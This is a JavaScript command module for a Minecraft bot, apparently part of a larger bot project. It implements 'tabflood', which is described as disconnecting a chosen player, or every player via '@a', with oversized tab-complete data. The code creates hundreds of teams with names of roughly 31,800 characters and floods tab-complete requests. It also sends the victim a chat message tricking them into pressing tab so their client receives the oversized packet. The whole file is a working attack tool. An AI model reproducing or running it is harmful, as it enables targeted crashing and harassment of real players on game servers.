'use strict';

const { cleanName, isUuid, isIp, regexProblem } = require('../filter');

// The target presses tab on `team list A`, so every team name starts with a
// capital A. The server filters that argument case-sensitively, and a lower
// case a is a different filter: the payload would then be empty.
const FILTER = 'A';
const DEFAULT_TEAMS = 300;
const DEFAULT_LENGTH = 31800;
const MIN_LENGTH = 16;
const MAX_LENGTH = 32600;
const MAX_TEAMS = 1000;
const MAX_TAB_ROOTS = 100;
const OPTIONS = ['all', 'teams', 'tab', 'stop'];

// The command block holds the whole command, so a team name can be far longer
// than a chat line. The tag in front keeps every name unique and keeps them all
// in the same tab filter.
function teamName(index, length) {
    const tag = `${FILTER}${index.toString(36).padStart(3, '0')}`;
    if (length <= tag.length) return tag.slice(0, length);
    return `${tag}${'x'.repeat(length - tag.length)}`;
}

function parseArgs(args) {
    const rest = [];
    let teams = DEFAULT_TEAMS;
    let length = DEFAULT_LENGTH;
    for (let i = 0; i < args.length; i += 1) {
        const arg = String(args[i]);
        if (arg === '--teams' || arg === '-t') {
            teams = Number(args[i + 1]);
            i += 1;
            continue;
        }
        if (arg.startsWith('--teams=')) {
            teams = Number(arg.slice('--teams='.length));
            continue;
        }
        if (arg === '--length' || arg === '-l') {
            length = Number(args[i + 1]);
            i += 1;
            continue;
        }
        if (arg.startsWith('--length=')) {
            length = Number(arg.slice('--length='.length));
            continue;
        }
        rest.push(arg);
    }
    return {
        target: String(rest[0] ?? '').trim(),
        option: String(rest[1] ?? 'all').trim().toLowerCase(),
        teams,
        length
    };
}

// The same shapes `kick` takes: a name, an address, a uuid, a regex or a
// selector. The bot is never a target.
function parseTarget(raw) {
    const text = String(raw || '').trim();
    if (!text) return null;
    const selector = text.match(/^@([aprs])(\[[^\]]*\])?$/i);
    if (selector) return { kind: 'selector', value: `@${selector[1].toLowerCase()}${selector[2] || ''}` };
    if (text.startsWith('re:')) return parseRegex(text.slice(3));
    if (text.length > 2 && text.startsWith('/') && text.endsWith('/')) {
        return parseRegex(text.slice(1, -1));
    }
    if (isUuid(text)) return { kind: 'uuid', value: text.toLowerCase().replace(/-/g, '') };
    if (isIp(text)) return { kind: 'ip', value: text };
    return { kind: 'name', value: cleanName(text) };
}

function parseRegex(pattern) {
    const problem = regexProblem(pattern);
    if (problem) return { kind: 'regex-refused', value: problem };
    return { kind: 'regex', value: new RegExp(pattern, 'i') };
}

function matches(bot, player, spec) {
    const name = cleanName(player?.name || player?.username);
    if (spec.kind === 'selector') return true;
    if (spec.kind === 'name') {
        if (name.toLowerCase() === spec.value.toLowerCase()) return true;
        return typeof bot.onlinePlayer === 'function' && bot.onlinePlayer(spec.value) === player;
    }
    if (spec.kind === 'uuid') {
        return String(player?.uuid || '').toLowerCase().replace(/-/g, '') === spec.value;
    }
    if (spec.kind === 'ip') {
        const ips = bot.filter?.playerIps?.(player);
        if (!ips) return false;
        for (const ip of ips) if (String(ip).trim() === spec.value) return true;
        return false;
    }
    if (spec.kind === 'regex') return spec.value.test(name);
    return false;
}

// One team is added with runTracked first. If the server refuses that name
// length the length is halved until a team is accepted, so the flood always uses
// the longest name this server takes. The rest go out through ctx.run, which is
// the core command block like every other command.
async function createTeams(ctx, teams, length) {
    const core = ctx.bot?.core;
    if (!core || core.ready !== true) {
        return { ok: false, error: 'Core is not ready; nothing was sent.' };
    }

    let size = Math.min(Math.max(Math.floor(length), MIN_LENGTH), MAX_LENGTH);
    let accepted = null;
    while (size >= MIN_LENGTH) {
        const name = teamName(0, size);
        const output = await core.runTracked(`team add ${name}`);
        const text = String(output ?? '').toLowerCase();
        // An empty answer only means the block did not print; an error word
        // means the server took the command and refused it.
        if (!text || !/(error|unknown|invalid|too long|failed|incorrect|not allowed)/.test(text)) {
            accepted = { size, name };
            break;
        }
        size = Math.floor(size / 2);
    }
    if (!accepted) return { ok: false, error: 'The server refused every team name length.' };

    const names = [accepted.name];
    for (let index = 1; index < teams; index += 1) {
        const name = teamName(index, accepted.size);
        if (!ctx.run(`team add ${name}`)) break;
        names.push(name);
    }
    return { ok: true, names, length: accepted.size };
}

// Every root command the registry knows is asked for its subcommands, and the
// server's own root list is asked for as well. Each answer is a suggestions
// packet, so this fills the tab-complete side as much as the bot can.
async function floodTabComplete(bot, registry) {
    if (typeof bot?.tabComplete !== 'function') return { ok: false, requested: 0 };
    const roots = new Set();
    for (const command of registry?.listAll?.() ?? []) {
        if (command?.name) roots.add(String(command.name).split(/\s+/)[0]);
    }
    try {
        for (const match of await bot.tabComplete('')) {
            const root = String(match).trim().split(/\s+/)[0];
            if (root) roots.add(root);
        }
    } catch {
        // A server that does not answer the empty request still has the
        // registry's names to ask about.
    }

    let requested = 0;
    for (const root of [...roots].slice(0, MAX_TAB_ROOTS)) {
        try {
            await bot.tabComplete(`${root} `);
        } catch {
            // One root that fails does not stop the flood.
        }
        requested += 1;
    }
    return { ok: true, requested, roots: roots.size };
}

// The target has to press tab themselves: the oversized suggestions packet only
// goes out as an answer to their own tab_complete request.
function notify(ctx, player, length) {
    if (!/^[A-Za-z0-9_]{1,16}$/.test(String(player?.name || ''))) return false;
    const text = `Press tab at the end of this: team list ${FILTER}`;
    const component = JSON.stringify({ text, color: 'red' });
    return ctx.run(`tellraw ${player.name} ${component}`);
}

module.exports = {
    name: 'tabflood',
    aliases: ['tabcrash', 'tabc', 'tabcr', 'tabk'],
    description:
        'Disconnect one online player with oversized tab-complete data. ' +
        'The target must press tab on `team list A`',
    usage: 'tabflood <player|ip|uuid|re:pattern|/pattern/|@a> [all|teams|tab|stop] ' +
        '[--teams N] [--length N]',
    level: 'trusted',
    hover: [
        'all: add the long teams, then tab-complete every root command the bot knows',
        'teams: only add the long teams, and tell the target to press tab',
        'tab: only ask the server to tab-complete every root command',
        'stop: remove the teams this command added',
        `teams: default ${DEFAULT_TEAMS}, length: default ${DEFAULT_LENGTH} characters`,
        'Every command goes through the core command block, never chat'
    ],

    async execute(ctx) {
        const parsed = parseArgs(ctx.args);

        // `stop` takes the word, so a player called "stop" is not a target.
        if (String(ctx.args[0] || '').trim().toLowerCase() === 'stop') {
            const names = ctx.bot.tabfloodTeams instanceof Set ? [...ctx.bot.tabfloodTeams] : [];
            if (!names.length) return ctx.reply('No teams to remove.');
            let removed = 0;
            for (const name of names) if (ctx.run(`team remove ${name}`)) removed += 1;
            ctx.bot.tabfloodTeams = new Set();
            return ctx.reply(`Removed ${removed} team${removed === 1 ? '' : 's'}.`);
        }

        if (!parsed.target) {
            return typeof ctx.help === 'function'
                ? ctx.help(this.name)
                : ctx.reply(`Usage: ${ctx.prefix}${this.usage || this.name}`);
        }
        if (!OPTIONS.includes(parsed.option)) {
            return ctx.reply(`Unknown option "${parsed.option}". Options: ${OPTIONS.join(', ')}.`);
        }
        if (!Number.isFinite(parsed.teams) || parsed.teams < 1 || parsed.teams > MAX_TEAMS) {
            return ctx.reply(`Teams must be a whole number from 1 to ${MAX_TEAMS}.`);
        }
        if (!Number.isFinite(parsed.length) || parsed.length < MIN_LENGTH || parsed.length > MAX_LENGTH) {
            return ctx.reply(`Length must be a whole number from ${MIN_LENGTH} to ${MAX_LENGTH}.`);
        }

        const spec = parseTarget(parsed.target);
        if (!spec) return ctx.reply(`Invalid target: ${parsed.target}`);
        if (spec.kind === 'regex-refused') {
            return ctx.reply(spec.value === 'Invalid regex.'
                ? `Invalid regex: ${parsed.target}`
                : `Tabflood regex refused: ${spec.value.replace(/^Filter regex refused: /, '')}`);
        }
        if (spec.kind === 'name' && typeof ctx.resolveName === 'function') {
            spec.value = await ctx.resolveName(spec.value);
        }

        const bot = ctx.bot;
        if (!bot?.core) return ctx.reply('Core is not ready; nothing was sent.');
        const online = bot.online instanceof Map ? [...bot.online.values()] : [];
        const self = cleanName(bot.server?.username);
        const everyone = online.filter(player => player?.name && cleanName(player.name) !== self);
        const hits = everyone.filter(player => matches(bot, player, spec));
        if (!hits.length) return ctx.reply(`Nobody online matches ${parsed.target}.`);

        const label = hits.map(player => player.name).join(', ');
        const wantTeams = parsed.option === 'all' || parsed.option === 'teams';
        const wantTab = parsed.option === 'all' || parsed.option === 'tab';

        let teamCount = 0;
        let teamLength = 0;
        if (wantTeams) {
            const built = await createTeams(ctx, Math.floor(parsed.teams), Math.floor(parsed.length));
            if (!built.ok) return ctx.reply(built.error);
            teamCount = built.names.length;
            teamLength = built.length;
            bot.tabfloodTeams = new Set(built.names);
            for (const player of hits) notify(ctx, player, teamLength);
            if (parsed.option === 'teams') {
                return ctx.reply(
                    `Created ${teamCount} team(s) of ${teamLength} characters for ${label}. ` +
                    `They must press tab on: team list ${FILTER}`
                );
            }
        }

        let tabRequested = 0;
        if (wantTab) {
            const tab = await floodTabComplete(bot, bot.registry);
            if (!tab.ok) {
                if (!wantTeams) return ctx.reply('Tab completion is not available.');
            } else {
                tabRequested = tab.requested;
            }
        }

        if (wantTeams) {
            return ctx.reply(
                `Flooding ${label}: ${teamCount} team(s) of ${teamLength} characters and ` +
                `${tabRequested} tab-complete request(s). ` +
                `The target must press tab on: team list ${FILTER}`
            );
        }
        return ctx.reply(
            `Asked the server to tab-complete ${tabRequested} root command(s). ` +
            `For the oversized suggestions packet, run: ${ctx.prefix || ''}tabflood ${parsed.target} teams`
        );
    }
};
